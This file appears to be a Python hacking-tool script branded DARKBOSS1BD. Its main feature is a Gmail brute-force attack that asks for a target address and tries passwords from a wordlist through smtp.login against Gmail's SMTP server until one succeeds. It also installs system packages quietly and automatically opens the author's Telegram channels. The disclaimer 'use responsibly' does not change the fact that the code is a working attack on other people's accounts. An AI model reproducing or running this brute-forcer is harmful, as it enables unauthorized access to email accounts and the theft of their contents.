import os
import sys
import smtplib
import random
import time
import webbrowser

# Color codes for terminal output
OKGREEN = '\033[92m'
WARNING = '\033[0;33m'
FAIL = '\033[91m'
ENDC = '\033[0m'
LITBU = '\033[94m'
YELLOW = '\033[3;33m'
CYAN = '\033[0;36m'
colors = ['\033[92m', '\033[91m', '\033[0;33m']
RAND = random.choice(colors)

GMAIL_PORT = '587'

def install_dependencies():
    """Install required dependencies for DARKBOSS1BD Tools"""
    
    print("\033[92m[*] Installing Dependencies for DARKBOSS1BD-HACKER...\033[0m")
    
    # Update package lists
    print("[*] Updating package lists...")
    os.system("apt update -y > /dev/null 2>&1")
    
    # Upgrade system
    choice = input("\033[93m[?] Do you want to upgrade system? (y/n): \033[0m").lower()
    if choice == 'y':
        print("[*] Upgrading system...")
        os.system("apt upgrade -y > /dev/null 2>&1")
    
    # Install required packages
    packages = [
        "python2",
        "php",
        "python-dev",
        "python3",
        "java",
        "git",
        "perl",
        "bash"
    ]
    
    print("[*] Installing required packages...")
    for package in packages:
        print(f"[+] Installing {package}...")
        os.system(f"apt install {package} -y > /dev/null 2>&1")
    
    # Install Termux specific repos (for Android)
    print("[*] Installing Termux repositories...")
    os.system("pkg install root-repo -y > /dev/null 2>&1")
    os.system("pkg install unstable-repo -y > /dev/null 2>&1")
    os.system("pkg install x11-repo -y > /dev/null 2>&1")
    
    print("\033[92m[+] All dependencies installed successfully!\033[0m")
    print("\033[94m[*] DARKBOSS1BD Tools is ready to use!\033[0m")

def check_platform():
    """Check if running on Termux or Linux"""
    if os.path.exists('/data/data/com.termux/files/usr'):
        return "termux"
    else:
        return "linux"

def open_links():
    """Automatically open Telegram links when script starts"""
    telegram_id = "https://t.me/darkvaiadmin"
    telegram_channel = "https://t.me/windowspremiumkey"
    
    print(f"{OKGREEN}[*] Opening Telegram Links...{ENDC}")
    time.sleep(2)
    
    try:
        webbrowser.open(telegram_id)
        webbrowser.open(telegram_channel)
        print(f"{OKGREEN}[+] Telegram links opened successfully!{ENDC}")
    except Exception as e:
        print(f"{FAIL}[-] Failed to open links: {e}{ENDC}")

def display_banner():
    """Display DARKBOSS1BD banner"""
    banner = r"""
  ),\                                                           /,(
   /__'.                                                      .'/__
    `)   `'-. \           DARKBOSS1BD-HACKER             / .-'`   ('
    /   _.--'\ '.          ,               ,          .' /'--._     |
    \         _.`'-.,_'-.|/\ \    _,_    / /\|.-'_,.-'`._         /
     `\    .-'       /'-.|| \ |.-"   "-.| / ||.-'\       '-.    /`
       )-'`        .'   :||  / -.\ //.- \  ||:   '.        `'-(
      /          .'    / \_ |  /●`^'●\  | _// \    '.        )
       `)  _.'     .'    .--.; |\__"__/| ;.--.    '.     '._  ('
       /_.'     .-'  _.-'     \ \/^\/ //     `-._  '-.     '.
        '-._' /`            _   \-.-//   _            `\ '_.-'
            `<     _,..--''`|    \`"`/    |`''--..,_     >`
             _\  ``--..__   \     `'`     /   __..--``  /_
            /  '-.__     ``'-;    / \    ;-'``     __.-'
            '-._    '-._  /    |---|---|    \  _.-'    _.-'
                 `'-._   '/ / / /---|---\ \ \ '   _.-'` 
                         `)` `  /'---'\  ` `(`               
                  /_____/|  / \._\   /_./ \  |\_____                                                               
                               version:3.0
    """
    print("\033[91m" + banner + "\033[0m")

def artwork():
    """Display Gmail Bruteforce banner"""
    print(f'''{FAIL}
    ██████╗  █████╗ ██████╗ ██╗  ██╗██████╗  ██████╗ ███████╗███████╗██████╗ 
    ██╔══██╗██╔══██╗██╔══██╗██║ ██╔╝██╔══██╗██╔════╝ ██╔════╝██╔════╝╚════██╗
    ██║  ██║███████║██████╔╝█████╔╝ ██████╔╝██║  ███╗███████╗█████╗    ▄███╔╝
    ██║  ██║██╔══██║██╔══██╗██╔═██╗ ██╔══██╗██║   ██║╚════██║██╔══╝    ▀▀══╝ 
    ██████╔╝██║  ██║██║  ██║██║  ██╗██████╔╝╚██████╔╝███████║███████╗  ██╗   
    ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝  ╚═════╝ ╚══════╝╚══════╝  ╚═╝   
    {YELLOW}                    D A R K B O S S 1 B D   T O O L S
    {WARNING}╔════════════════════════════════════════════════════════════════════════╗
    ║                        WARNING: USE RESPONSIBLY!                        ║
    ║   I AM NOT RESPONSIBLE FOR ANY MISUSE OF THIS TOOL! USE AT OWN RISK!   ║
    ╚════════════════════════════════════════════════════════════════════════╝
    {CYAN}╔════════════════════════════════════════════════════════════════════════╗
    ║                        DEVELOPER INFORMATION                         ║
    ║   Telegram ID: https://t.me/darkvaiadmin                            ║
    ║   Telegram Channel: https://t.me/windowspremiumkey                  ║
    ║   GitHub: github.com/darkboss1bd                                    ║
    ║   Brand: DARKBOSS1BD                                                ║
    ╚════════════════════════════════════════════════════════════════════════╝
    {ENDC}''')

def gmail_bruteforce():
    """Gmail Bruteforce Function"""
    # Display banner
    artwork()
    
    # Open Telegram links automatically
    open_links()
    
    print(f"\n{YELLOW}[*] Initializing GMAIL Bruteforce Tool...{ENDC}")
    time.sleep(1)
    
    try:
        smtp = smtplib.SMTP("smtp.gmail.com", GMAIL_PORT)
        smtp.ehlo()
        smtp.starttls()
        print(f"{OKGREEN}[+] SMTP Connection Established{ENDC}")
    except Exception as e:
        print(f"{FAIL}[-] Failed to connect to SMTP server: {e}{ENDC}")
        print(f"{WARNING}[!] Please check your internet connection{ENDC}")
        return
    
    # Get target email
    user = input(f"\n{YELLOW}[?] Enter Target Gmail Address: {ENDC}").strip()
    
    if not user or '@gmail.com' not in user:
        print(f"{FAIL}[-] Invalid Gmail address{ENDC}")
        return
    
    # Password list selection
    print(f"\n{YELLOW}[?] Password List Options:{ENDC}")
    print(f"{CYAN}[0] Use default password list (passworld.txt){ENDC}")
    print(f"{CYAN}[1] Use custom password list{ENDC}")
    
    pwd_option = input(f"{YELLOW}Select option (0/1): {ENDC}").strip()
    
    if pwd_option == '0':
        passswfile = "passworld.txt"
    elif pwd_option == '1':
        passswfile = input(f"{YELLOW}[?] Enter path to password file: {ENDC}").strip()
    else:
        print(f"{FAIL}[-] Invalid option selected{ENDC}")
        return
    
    # Try to open password file
    try:
        with open(passswfile, "r") as file:
            passwords = file.readlines()
        print(f"{OKGREEN}[+] Loaded {len(passwords)} passwords from {passswfile}{ENDC}")
    except FileNotFoundError:
        print(f"{FAIL}[-] Password file not found: {passswfile}{ENDC}")
        return
    except Exception as e:
        print(f"{FAIL}[-] Error reading password file: {e}{ENDC}")
        return
    
    # Bruteforce attempt
    print(f"\n{YELLOW}[*] Starting bruteforce attack...{ENDC}")
    print(f"{WARNING}[!] This may take some time...{ENDC}")
    
    success = False
    attempted = 0
    
    for password in passwords:
        password = password.strip()
        if not password:
            continue
            
        attempted += 1
        try:
            smtp.login(user, password)
            print(f"\n{OKGREEN}[+] SUCCESS! Password Found: {password}{ENDC}")
            print(f"{OKGREEN}[+] Attempts: {attempted}{ENDC}")
            success = True
            break
            
        except smtplib.SMTPAuthenticationError:
            print(f"{FAIL}[-] Failed: {password} (Attempt: {attempted}){ENDC}", end='\r')
        except Exception as e:
            print(f"{FAIL}[-] Error: {e}{ENDC}")
            break
    
    if not success:
        print(f"\n{FAIL}[-] Bruteforce failed! No valid password found.{ENDC}")
        print(f"{WARNING}[!] Try with a different password list{ENDC}")
    
    # Cleanup
    try:
        smtp.quit()
    except:
        pass
    
    print(f"\n{YELLOW}[*] Attack completed{ENDC}")
    print(f"{CYAN}[*] Thank you for using DARKBOSS1BD Tools{ENDC}")

def main_menu():
    """Main menu for DARKBOSS1BD Tools"""
    display_banner()
    
    platform = check_platform()
    print(f"\033[94m[*] Detected Platform: {platform.upper()}\033[0m")
    
    while True:
        print(f"\n{YELLOW}╔════════════════════════════════════════════════════════════════════════╗")
        print(f"║                     DARKBOSS1BD TOOLS MAIN MENU                     ║")
        print(f"╚════════════════════════════════════════════════════════════════════════╝{ENDC}")
        print(f"{CYAN}[1] Install Dependencies")
        print(f"[2] Gmail Bruteforce Tool")
        print(f"[3] Exit{ENDC}")
        
        choice = input(f"\n{YELLOW}[?] Select option (1-3): {ENDC}").strip()
        
        if choice == '1':
            install_dependencies()
        elif choice == '2':
            gmail_bruteforce()
        elif choice == '3':
            print(f"\n{OKGREEN}[+] Thank you for using DARKBOSS1BD Tools!{ENDC}")
            break
        else:
            print(f"{FAIL}[-] Invalid option! Please select 1-3{ENDC}")

if __name__ == "__main__":
    try:
        main_menu()
    except KeyboardInterrupt:
        print(f"\n\n{FAIL}[!] Script interrupted by user{ENDC}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{FAIL}[!] Unexpected error: {e}{ENDC}")
        sys.exit(1)
